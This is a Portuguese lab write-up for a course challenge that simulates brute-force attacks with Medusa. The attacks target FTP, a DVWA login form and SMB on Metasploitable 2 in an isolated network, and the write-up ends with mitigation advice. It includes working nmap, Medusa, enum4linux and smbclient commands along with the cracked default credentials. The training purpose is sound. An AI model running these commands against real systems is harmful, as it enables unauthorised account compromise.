# 🛡️ Simulação de Ataques de Força Bruta com Medusa em Ambiente Controlado

Projeto prático desenvolvido para o desafio de cibersegurança da **DIO**, focado na implementação de um laboratório isolado utilizando **Kali Linux** e **Metasploitable 2** para simular ataques de força bruta (FTP, Web/DVWA e SMB), validar acessos e documentar medidas de prevenção e mitigação.

---

## 🖥️ 1. Arquitetura e Configuração do Ambiente

* **Virtualizador:** Oracle VM VirtualBox (Host Linux Ubuntu)
* **Modo de Rede:** Rede Interna (`intnet`) — ambiente 100% isolado sem acesso à internet externa
* **Máquina Atacante:** Kali Linux 2026.3 (`192.168.50.20/24`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.50.30/24`)

### Configuração de Rede e Teste de Conectividade
```bash
# Atribuição de IP estático no Kali Linux
sudo ip addr add 192.168.50.20/24 dev eth0

# Atribuição de IP estático no Metasploitable 2
sudo ifconfig eth0 192.168.50.30 netmask 255.255.255.0 up

# Validação de conectividade (0% de perda de pacotes)
ping -c 4 192.168.50.30
```

---

## 🔍 2. Fase 1: Reconhecimento (Nmap)

Para identificar os serviços ativos e suas respectivas versões nas portas alvo (`21`, `22`, `80`, `139` e `445`), foi executado o seguinte comando:

```bash
nmap -sV -sC -p 21,22,80,445,139 192.168.50.30
```

### Resultados Obtidos
* **21/tcp (FTP):** `vsftpd 2.3.4` — Login anônimo permitido (`Anonymous FTP login allowed - FTP code 230`) e tráfego em texto claro.
* **22/tcp (SSH):** `OpenSSH 4.7p1 Debian 8ubuntu1` (protocolo 2.0).
* **80/tcp (HTTP):** `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` — Hospedando a aplicação web do Metasploitable 2 (DVWA).
* **139/tcp e 445/tcp (SMB):** `Samba smbd 3.0.20-Debian` — Assinatura de mensagens desabilitada (`message_signing: disabled`).

---

## 📝 3. Fase 2: Criação das Wordlists Personalizadas

Foram criadas listas simples de usuários e senhas no diretório de trabalho do Kali Linux para simular ataques de dicionário e *Password Spraying*:

```bash
# Wordlists gerais (FTP e DVWA)
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

# Wordlists direcionadas para Password Spraying (SMB)
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

---

## ⚔️ 4. Fase 3: Cenários de Ataque com Medusa

### Cenário A: Força Bruta em Serviço FTP (Porta 21)

#### 1. Teste Manual de Baseline
Antes da automação, confirmou-se o comportamento padrão do serviço FTP diante de uma credencial incorreta:
```text
ftp 192.168.50.30
Name: msfadmin
Password: [senha incorreta]
530 Login incorrect.
```

#### 2. Execução do Ataque Automatizado (Medusa)
Foi utilizado o módulo `ftp` do Medusa v2.3 com 6 threads simultâneas (`-t 6`):
```bash
medusa -h 192.168.50.30 -U users.txt -P pass.txt -M ftp -t 6
```

**Evidência de Descoberta:**
```text
2026-12-17 22:39:03 ACCOUNT FOUND: [ftp] Host: 192.168.50.30 User: msfadmin Password: msfadmin [SUCCESS]
```

#### 3. Validação do Acesso
O acesso foi comprovado realizando login manual no servidor FTP com a credencial descoberta (`msfadmin:msfadmin`):
```text
Connected to 192.168.50.30.
220 (vsFTPd 2.3.4)
Name (192.168.50.30:kali): msfadmin
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
```

---

### Cenário B: Automação em Formulário Web — DVWA (Porta 80)

#### 1. Validação do Serviço Web
Antes de iniciar os testes no formulário, verificou-se a disponibilidade do servidor Apache e do PHP via `curl`:
```bash
curl -I http://192.168.50.30
# Retorno: HTTP/1.1 200 OK (Apache/2.2.8 / PHP/5.2.4)
```

#### 2. Troubleshooting: Atualização do Comando Antigo para o Medusa v2.3
Durante os testes no **Medusa v2.3**, o comando antigo frequentemente encontrado em documentações legadas falhou e precisou ser atualizado:

```bash
# ❌ Comando antigo testado (Não funcionou no Medusa v2.3)
medusa -h 192.168.50.30 -U users.txt -P pass.txt -M http \
-m DIR:/dvwa/vulnerabilities/brute/ \
-m FORM-DATA:"get:?username=^USER^&password=^PASS^&Login=Login" \
-m COOKIE:"PHPSESSID=...; security=low" \
-m DENY-SIGNAL:"Username and/or password incorrect."
```

* **Motivos da falha no comando antigo:**
  1. O módulo `-M http` realiza apenas autenticação HTTP Basic/NTLM e ignorou os parâmetros `FORM-DATA`, `COOKIE` e `DENY-SIGNAL` (`WARNING: Invalid method`), gerando falsos positivos para todas as combinações.
  2. Tentativas diretas contra `dvwa/login.php` retornavam `error code 302` devido ao redirecionamento HTTP pós-login não seguido nativamente pelo módulo.
* **Atualizações aplicadas após consulta ao módulo (`medusa -M web-form -q`):**
  1. Troca do módulo `-M http` para **`-M web-form`** (`web-form.mod 2.1`).
  2. Substituição do parâmetro obsoleto `-m COOKIE` pela diretiva oficial **`-m CUSTOM-HEADER`**.
  3. Separação correta entre o caminho do endpoint (`-m FORM:"dvwa/vulnerabilities/brute/"`) e os campos do formulário (`-m FORM-DATA:"get?username=&password=&Login=Login"`).
  4. Geração prévia do cookie `PHPSESSID` via `curl` e sobrescrita do nível padrão (`security=high`) para `security=low`.

#### 3. Execução do Comando Atualizado e Evidência
```bash
# 1. Obtenção do token de sessão válido
curl -i -s -d "username=admin&password=password&Login=Login" http://192.168.50.30/dvwa/login.php | grep -i "Set-Cookie"

# 2. Execução do ataque atualizado com Medusa v2.3
medusa -h 192.168.50.30 -U users.txt -P pass.txt -M web-form \
-m FORM:"dvwa/vulnerabilities/brute/" \
-m FORM-DATA:"get?username=&password=&Login=Login" \
-m CUSTOM-HEADER:"Cookie: PHPSESSID=380abc59c19f704698fb402ee4b3123f; security=low" \
-m DENY-SIGNAL:"Username and/or password incorrect."
```

**Evidência de Descoberta:**
```text
2026-12-18 22:31:40 ACCOUNT FOUND: [web-form] Host: 192.168.50.30 User: admin Password: password [SUCCESS]
```

---

### Cenário C: Enumeração de Usuários e Password Spraying em SMB (Porta 445)

#### 1. Enumeração de Usuários (`enum4linux`)
Para mapear contas válidas e compartilhamentos expostos pelo serviço Samba (`Samba 3.0.20-Debian`) via sessões nulas (*Null Sessions*), foi executada a varredura completa salvando o relatório para análise:
```bash
enum4linux -a 192.168.50.30 | tee enum4_output.txt
less enum4_output.txt
```
A partir da inspeção do arquivo gerado, identificaram-se usuários locais válidos no sistema (como `user`, `msfadmin` e `service`), utilizados para montar a wordlist alvo `smb_users.txt`.

#### 2. Execução de Password Spraying com Medusa (`smbnt`)
Com os usuários enumerados, executou-se o ataque utilizando o módulo `smbnt` com controle de concorrência (`-t 2 -T 50`):
```bash
medusa -h 192.168.50.30 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Evidência de Descoberta (com privilégio administrativo confirmado via `ADMIN$`):**
```text
2026-12-19 11:51:15 ACCOUNT FOUND: [smbnt] Host: 192.168.50.30 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

#### 3. Validação do Acesso (`smbclient`)
O acesso ao servidor SMB e a listagem dos compartilhamentos disponíveis foram validados utilizando o cliente oficial `smbclient`:
```bash
smbclient -L //192.168.50.30 -U msfadmin
```

**Compartilhamentos expostos confirmados:**
```text
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
```

---

## 🛡️ 5. Recomendações de Prevenção e Mitigação

Com base nas vulnerabilidades exploradas nos três serviços durante o laboratório, recomendam-se as seguintes contramedidas defensivas:

### Controles Gerais de Autenticação
* **Políticas de Senhas Fortes:** Exigir senhas complexas (mínimo de 12 caracteres, combinando letras maiúsculas, minúsculas, números e símbolos) e proibir o uso de credenciais padrão ou idênticas ao nome de usuário (como `msfadmin:msfadmin` e `admin:password`).
* **Bloqueio de Conta e Rate Limiting:** Configurar limitação de tentativas falhas por minuto e bloqueio temporário de conta (*Account Lockout*) após 3 a 5 erros consecutivos para inviabilizar ataques automatizados.
* **Autenticação Multifator (MFA):** Implementar MFA em serviços críticos e painéis administrativos para que o comprometimento da senha não resulte em acesso imediato.
* **Monitoramento e Resposta (SIEM / Fail2Ban):** Utilizar ferramentas como **Fail2Ban** para banir automaticamente endereços IP que gerem picos de falhas de autenticação nos logs (`/var/log/auth.log`, logs do Apache e Samba).

### Mitigações Específicas por Serviço
* **FTP (Porta 21):**
  * Substituir o protocolo FTP legado (que trafega credenciais em texto claro) por **SFTP** (*SSH File Transfer Protocol*) ou **FTPS**.
  * Desabilitar o acesso anônimo (`anonymous_enable=NO` no `vsftpd.conf`) e atualizar o serviço `vsftpd 2.3.4` (conhecido por conter backdoor crítico).
* **Aplicações Web / DVWA (Porta 80):**
  * Implementar tokens **anti-CSRF** e **CAPTCHA** após tentativas falhas de login.
  * Configurar flags de segurança nos cookies de sessão (`HttpOnly`, `Secure` e `SameSite`) e forçar o tráfego via **HTTPS** (TLS 1.2+).
  * Implantar um **WAF** (*Web Application Firewall*) para detectar e bloquear padrões automatizados de enumeração.
* **SMB / Samba (Portas 139 e 445):**
  * Desativar sessões nulas (*Null Sessions*) definindo `restrict anonymous = 2` no `smb.conf` para impedir que ferramentas como o `enum4linux` listem usuários sem autenticação.
  * Habilitar a assinatura de pacotes SMB (`server signing = mandatory`) e desativar protocolos legados inseguros (`SMBv1`), restringindo o acesso às portas `139/445` via firewall apenas para sub-redes autorizadas.
